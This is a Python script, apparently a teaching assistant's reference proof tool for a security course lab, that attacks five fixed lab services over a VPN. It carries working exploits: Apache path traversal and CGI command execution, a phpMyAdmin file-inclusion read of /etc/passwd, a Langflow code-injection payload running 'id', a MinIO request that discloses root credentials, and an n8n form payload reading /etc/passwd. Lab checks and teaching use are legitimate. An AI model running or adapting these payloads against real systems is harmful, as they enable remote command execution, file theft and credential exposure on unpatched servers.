#!/usr/bin/env python3
"""TA reference proofs for five fixed CPEG target-A services. No host access."""
import argparse
import datetime
import http.cookiejar
import json
import os
from pathlib import Path
import re
import subprocess
import tempfile
import time
import urllib.error
import urllib.request

TARGETS = {
    'apache': ('10.8.1.10', 80),
    'langflow': ('10.8.1.11', 7860),
    'phpmyadmin': ('10.8.1.12', 80),
    'minio': ('10.8.1.15', 9000),
    'n8n': ('10.8.1.18', 5678),
}
FLOW = 'e8b4f8c2-7a1d-4e5f-9b3c-2a6d8f0e1b4a'
TOKEN_PATTERN = r'[A-Za-z0-9][A-Za-z0-9_-]{2,39}'


def route_is_tunnel(record):
    return str(record.get('dev', '')).startswith(('tun', 'tap', 'ovpn'))


def require_tunnel(ip):
    result = subprocess.check_output(['ip', '-j', 'route', 'get', ip], text=True)
    records = json.loads(result)
    if not records or not route_is_tunnel(records[0]):
        raise RuntimeError('Target route is not a tunnel. Stop and reconnect OpenVPN inside Kali.')
    return records[0]


def langflow_payload(token):
    # A deliberate exception returns a fresh token plus id output in build events.
    code = ('from lfx.custom import Component\n\n'
            '_proof = exec("raise Exception(\'' + token +
            ': \' + __import__(\'os\').popen(\'id\').read())")\n\n'
            'class CpegProof(Component):\n'
            '    display_name = "CPEG proof"\n'
            '    def build(self) -> None:\n'
            '        pass\n')
    return {'data': {'nodes': [{
        'id': 'CustomComponent-cpeg', 'type': 'genericNode',
        'data': {'id': 'CustomComponent-cpeg', 'type': 'CustomComponent', 'node': {
            'template': {'code': {'type': 'str', 'value': code}, '_type': 'CustomComponent'},
            'base_classes': ['CustomComponent'], 'display_name': 'Custom Component',
            'outputs': [{'types': ['CustomComponent'], 'name': 'Custom Component'}],
        }},
    }], 'edges': []}}


def n8n_payload(path='/etc/passwd'):
    return {'data': {'field-0': 'CPEG proof', 'field-1': 'lab@example.invalid'},
            'files': {'field-2': {'filepath': path, 'originalFilename': 'proof.txt',
                                   'mimetype': 'text/plain', 'size': 12345}}}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class Proof:
    def __init__(self, lab, token):
        self.lab, self.token = lab, token
        self.ip, self.port = TARGETS[lab]
        self.base = f'http://{self.ip}:{self.port}'
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
            NoRedirect(), urllib.request.HTTPCookieProcessor(self.jar))
        self.out = Path(tempfile.mkdtemp(prefix=f'cpeg-{lab}-'))
        self.records = []

    def request(self, label, path='/', data=None, headers=None, method=None):
        if not path.startswith('/') or path.startswith('//'):
            raise ValueError('Only relative paths on the fixed lab address are allowed')
        require_tunnel(self.ip)
        body = json.dumps(data).encode() if isinstance(data, dict) else data
        hdrs = {'User-Agent': 'CPEG-TA-reference/1', **(headers or {})}
        if isinstance(data, dict):
            hdrs['Content-Type'] = 'application/json'
        req = urllib.request.Request(self.base + path, data=body, headers=hdrs, method=method)
        try:
            response = self.opener.open(req, timeout=10)
        except urllib.error.HTTPError as e:
            response = e
        with response:
            raw = response.read(1_048_577)
            if len(raw) > 1_048_576:
                raise RuntimeError('Response exceeds the 1 MiB proof limit')
            status = response.code
            response_headers = dict(response.headers)
        (self.out / (label + '.body')).write_bytes(raw)
        record = {'label': label, 'url': self.base + path,
                  'method': req.get_method(), 'status': status,
                  'request_headers': hdrs, 'request_body': body.decode() if body else None,
                  'response_headers': response_headers}
        # Cookie values and MinIO credentials remain only in this private directory.
        self.records.append(record)
        (self.out / 'requests.json').write_text(json.dumps(self.records, indent=2))
        print(f'{label}: HTTP {status}; {len(raw)} bytes')
        return status, raw

    def execute(self):
        self.request('baseline')
        if self.lab == 'apache':
            _, raw = self.request('file-read', '/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd')
            read_ok = re.search(rb'(?m)^root:[^\n]*:0:0:', raw) is not None
            self.request('missing-file', '/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/cpeg_missing_' + self.token)
            _, raw = self.request('command', '/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh',
                data=f'echo; printf "{self.token}\\n"; id'.encode())
            return {'file_read': read_ok, 'token_and_id': self.token.encode() in raw and b'uid=' in raw}
        if self.lab == 'phpmyadmin':
            path = '/index.php?target=db_sql.php%253f/../../../../../../../../etc/'
            _, raw = self.request('file-read', path + 'passwd')
            self.request('missing-file', path + 'cpeg_missing_' + self.token)
            return {'file_read': re.search(rb'(?m)^root:[^\n]*:0:0:', raw) is not None}
        if self.lab == 'langflow':
            cookie = {'Cookie': 'client_id=cpeg-' + self.token}
            payload = langflow_payload(self.token)
            (self.out / 'langflow-payload.json').write_text(json.dumps(payload, indent=2))
            _, raw = self.request('build', f'/api/v1/build_public_tmp/{FLOW}/flow', payload, cookie)
            job = json.loads(raw).get('job_id')
            if not job:
                raise RuntimeError('Build returned no job_id; inspect private response')
            # Only UUID-shaped job identifiers can become a URL path.
            if not re.fullmatch(r'[A-Fa-f0-9-]{32,36}', str(job)):
                raise RuntimeError('Unexpected job_id format')
            seen = b''
            for i in range(10):
                _, raw = self.request(f'events-{i:02d}',
                    f'/api/v1/build_public_tmp/{job}/events?event_delivery=polling', headers=cookie)
                seen += raw
                if self.token.encode() in seen and b'uid=' in seen:
                    break
                time.sleep(1)
            return {'job_id': job, 'fresh_token_and_id_in_events': self.token.encode() in seen and b'uid=' in seen}
        if self.lab == 'minio':
            _, raw = self.request('disclosure', '/minio/bootstrap/v1/verify', b'',
                {'Content-Type': 'application/x-www-form-urlencoded'}, 'POST')
            obj = json.loads(raw)
            def values(x):
                if isinstance(x, dict):
                    yield x
                    for v in x.values(): yield from values(v)
                elif isinstance(x, list):
                    for v in x: yield from values(v)
            envs = next((v for v in values(obj) if 'MINIO_ROOT_PASSWORD' in v), {})
            return {'root_user_disclosed': bool(envs.get('MINIO_ROOT_USER')),
                    'root_password_disclosed': bool(envs.get('MINIO_ROOT_PASSWORD')),
                    'console_login': 'Manual verification required; do not print the password'}
        if self.lab == 'n8n':
            self.request('public-form', '/form/vulnerable-form')
            payload = n8n_payload()
            (self.out / 'n8n-payload.json').write_text(json.dumps(payload, indent=2))
            _, raw = self.request('file-read', '/form/vulnerable-form', payload)
            ok = re.search(rb'(?m)^root:[^\n]*:0:0:', raw) is not None
            self.request('missing-file', '/form/vulnerable-form', n8n_payload('/etc/cpeg_missing_' + self.token))
            return {'file_read': ok, 'field_key': 'field-2 maps to document in the seeded workflow'}
        raise AssertionError('Unknown lab')


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('lab', choices=TARGETS)
    parser.add_argument('--token', required=True, help='Fresh TA-issued 3–40 character alphanumeric token')
    parser.add_argument('--dry-run', action='store_true', help='Validate configuration without network activity')
    args = parser.parse_args()
    if not re.fullmatch(TOKEN_PATTERN, args.token):
        parser.error('Token must match ' + TOKEN_PATTERN)
    if args.dry_run:
        payload = langflow_payload(args.token) if args.lab == 'langflow' else n8n_payload() if args.lab == 'n8n' else None
        print(json.dumps({'dry_run': True, 'target': TARGETS[args.lab], 'payload': payload}, indent=2))
        return
    os.umask(0o077)
    proof = Proof(args.lab, args.token)
    try:
        results = proof.execute()
        (proof.out / 'result.json').write_text(json.dumps({'lab': args.lab,
            'utc': datetime.datetime.now(datetime.timezone.utc).isoformat(),
            'token': args.token, 'results': results}, indent=2))
        print(json.dumps(results, indent=2))
    finally:
        print('Private evidence directory:', proof.out)
    # This is a reference reproduction helper, not an automatic grading system.


if __name__ == '__main__':
    main()
